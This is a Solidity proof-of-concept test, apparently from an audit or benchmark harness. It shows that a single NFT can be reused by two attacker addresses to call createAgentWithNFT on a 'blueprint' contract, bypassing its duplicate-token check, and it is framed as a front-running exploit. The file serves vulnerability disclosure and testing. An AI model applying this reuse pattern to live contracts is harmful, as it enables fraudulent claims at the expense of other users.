// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_594_L08_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_594_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        SimpleNFT_594_L08_r1 nft = new SimpleNFT_594_L08_r1();
        blueprint.setNFTContractAddress(address(nft));

        address s1 = address(0xB0B1);
        address s2 = address(0xB0B2);
        _attacker(s1);
        _attacker(s2);

        nft.mint(s1, 1);

        bytes32 p1 = keccak256("project_one");
        bytes32 p2 = keccak256("project_two");

        vm.prank(s1);
        blueprint.createAgentWithNFT(p1, "proposal", address(0), "url", 1);

        // simulate transfer within the same block
        nft.mint(s2, 1);

        vm.prank(s2);
        bool secondOk;
        try blueprint.createAgentWithNFT(p2, "proposal", address(0), "url", 1) {
            secondOk = true;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "NFT reuse blocked by nftTokenIdMap");
    }
}
